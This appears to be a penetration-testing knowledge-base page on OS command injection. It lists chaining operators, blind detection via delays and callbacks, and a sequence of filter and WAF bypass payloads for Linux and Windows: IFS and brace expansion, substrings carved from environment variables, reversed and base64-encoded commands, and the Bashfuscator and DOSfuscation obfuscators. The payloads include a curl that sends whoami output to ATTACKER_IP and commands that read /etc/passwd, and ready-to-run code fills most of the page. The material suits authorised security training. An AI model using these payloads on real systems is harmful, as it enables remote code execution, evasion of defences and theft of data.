---
tool: Command injection
slug: command-injection
kind: technique
stages: [pre-compromise]
group: web
order: 65
targets: [windows, linux]
category: OS command injection and filter bypass
platforms: [web, linux, windows]
services: [http, https]
ports: [80, 443, 8080, 8443]
tags: [command-injection, rce, injection, waf-bypass, filter-bypass, obfuscation, character-insertion, ifs, brace-expansion, bashfuscator, dosfuscation, blind, base64]
attack: [T1190, T1059, T1140]
summary: When user input reaches a system command unsanitised, you append your own. The operators that chain a command on, how to confirm it (visible or blind), and the full ladder of filter and WAF bypasses — spaces, slashes, case, reversing, encoding — up to automated obfuscators.
references:
  - PayloadsAllTheThings: Command Injection | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection
  - OWASP: Command Injection | https://owasp.org/www-community/attacks/Command_Injection
  - Bashfuscator | https://github.com/Bashfuscator/Bashfuscator
  - Invoke-DOSfuscation | https://github.com/danielbohannon/Invoke-DOSfuscation
---

## When to reach for it

Any input whose value is passed into a system command on the back end — a host checker that `ping`s your IP, a PDF namer that calls `touch`, a converter that shells out to a binary. The vulnerable functions are language-agnostic (`system`/`exec`/`shell_exec`/`passthru`/`popen` in PHP, `child_process.exec`/`spawn` in NodeJS, backticks in Ruby/Perl, and so on): if your string lands in one unsanitised, you can escape the intended command and run your own. The same operators work regardless of language, framework or OS.

## Injection operators

Write your expected input (e.g. an IP), then an operator, then your command (`127.0.0.1; whoami`):

- `;` — run both. **Not** in Windows CMD, but works in Windows PowerShell.
- `%0a` (newline) — run both. Commonly **not** blacklisted because it is needed in legitimate input, so it is the first operator to try against a filter.
- `&` — run both (the second command's output is often shown first).
- `|` — pipe; usually only the second command's output is shown.
- `&&` — the second runs only if the first succeeds.
- `||` — the second runs only if the first *fails*; start the payload with `|| whoami` (no IP) to break `ping` on purpose and get a clean single output.
- `` `whoami` `` and `$(whoami)` — sub-shell substitution (Linux).

If the obvious ones are filtered, work through *all* of them: a filter that blocks `;`, `|`, `||` and even `%0a` can still fall to the background operator `&` (`%26`), which runs both commands and shows the second one's output.

## Detecting it

Detection *is* exploitation: append a command and watch the output change. When you get nothing back, go blind — force a measurable delay or a callback to you:

```bash
127.0.0.1; whoami                 # visible: output of both commands
127.0.0.1 && id                   # visible, only if ping succeeds
|| whoami                         # force the second command by failing the first
127.0.0.1; ping -c 10 ATTACKER_IP # blind: a 10s delay = injection confirmed
127.0.0.1; curl ATTACKER_IP/`whoami`   # blind: exfil via a request to your listener
```

## Bypassing front-end validation

An input box that rejects non-IP values with no network request is validating in the browser only — back ends frequently trust that and never re-check. Bypass it by talking to the back end directly: intercept a normal request in Burp/ZAP (send to Repeater), paste your payload, **URL-encode** it (`CTRL+U` in Burp) and send — or skip the proxy entirely with curl:

```bash
curl -s 'http://TARGET/ping.php' --data 'ip=127.0.0.1%3b+whoami'   # ; and space URL-encoded
```

## Identifying the filter

If a back-end blacklist or WAF blocks you, find *what* it blocked by reducing the payload one character at a time (`127.0.0.1`, then `127.0.0.1;`, then `127.0.0.1; w`…). Where the error shows in the output field, the app rejected it; a separate page echoing your IP and request usually means a WAF. Once you know which character or word trips it, pick the matching bypass below.

## Bypassing character filters (Linux)

```bash
# Spaces — a very common block (an IP has none):
127.0.0.1%0a%09whoami             # a tab (%09) is accepted where a space is not
127.0.0.1%0a${IFS}whoami          # $IFS defaults to space/tab -> works as a separator
127.0.0.1%0a{cat,/etc/passwd}     # brace expansion inserts the spaces for you

# Slashes, semicolons, any single char — carve it out of an environment variable:
echo ${PATH:0:1}                  # -> /     (first char of $PATH)
echo ${LS_COLORS:10:1}            # -> ;     (use printenv to hunt for a char you need)
# so a space + semicolon with zero literal specials:
127.0.0.1${LS_COLORS:10:1}${IFS}whoami

# Character shifting — take the ASCII char one before the one you want (man ascii):
echo $(tr '!-}' '"-~'<<<[)        # [ (91) shifted +1 -> \  (92)
```

## Bypassing character filters (Windows)

```powershell
echo %HOMEPATH:~6,-11%            # CMD substring -> \
$env:HOMEPATH[0]                  # PowerShell, index a char -> \
Get-ChildItem Env:                # list variables to find a char you need
```

## Command obfuscation (against a WAF)

```bash
# Character insertion — split a blacklisted command WORD with no-op quotes/escapes:
w'h'oami     who""ami     w\h\o\ami     who$@ami     # Linux: every form still runs as "whoami"
c''at${IFS}${PATH:0:1}flag.txt                       # combine: hide "cat", the space and the "/" in one payload
#   Windows CMD: who^ami      PowerShell: who""ami

# Case manipulation — CMD/PowerShell are case-insensitive; bash is not, so fold it back:
WhOaMi                                      # Windows: runs as-is
$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")            # Linux: force lower-case
$(a="WhOaMi";printf %s "${a,,}")            # Linux: same, bash parameter expansion

# Reversed command — never contains the real word:
echo 'whoami' | rev                         # -> imaohw
$(rev<<<'imaohw')                           # Linux: reverse back in a sub-shell and run
# Windows PowerShell:
#   "whoami"[-1..-20] -join ''              -> imaohw
#   iex "$('imaohw'[-1..-20] -join '')"     reverse back and run

# Encoded command — survives filtered/URL-decoded characters (<<< avoids a pipe):
echo -n 'cat /etc/passwd | grep 33' | base64            # -> Y2F0...Mw==
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)
```

Windows base64 must be UTF-16LE. Encode on Windows or on Linux, then run with a PowerShell sub-shell:

```powershell
[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('whoami'))   # -> dwBoAG8AYQBtAGkA
# on Linux:  echo -n whoami | iconv -f utf-8 -t utf-16le | base64
iex "$([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('dwBoAG8AYQBtAGkA')))"
```

## Automated obfuscators

When hand-rolled tricks are not enough, let a tool mangle the command — then run the output through command injection:

```bash
# Linux — Bashfuscator (keep it short, or it can emit a million characters):
git clone https://github.com/Bashfuscator/Bashfuscator && cd Bashfuscator
pip3 install setuptools==65 && python3 setup.py install --user
./bashfuscator/bin/bashfuscator -c 'cat /etc/passwd' -s 1 -t 1 --no-mangling --layers 1
```

```powershell
# Windows — Invoke-DOSfuscation (interactive; also runs under pwsh on Linux):
git clone https://github.com/danielbohannon/Invoke-DOSfuscation.git ; cd Invoke-DOSfuscation
Import-Module .\Invoke-DOSfuscation.psd1 ; Invoke-DOSfuscation
#   SET COMMAND type C:\Users\htb-student\Desktop\flag.txt
#   encoding   ->   1
```

## Notes

Every bypass must itself avoid the filtered characters — an obfuscated payload that still contains a blacklisted space or slash will be rejected, and it looks like the technique failed. Combine them: fold case *and* replace spaces, or base64 a payload *and* carve the operators from environment variables. Injection operators are not unique to the shell — the same thinking drives SQL (`' ; -- /* */`), LDAP (`* ( ) & |`) and header (`%0d %0a`) injection. Only test applications in scope; a confirmed callback or delay is enough to prove the finding without running anything destructive.
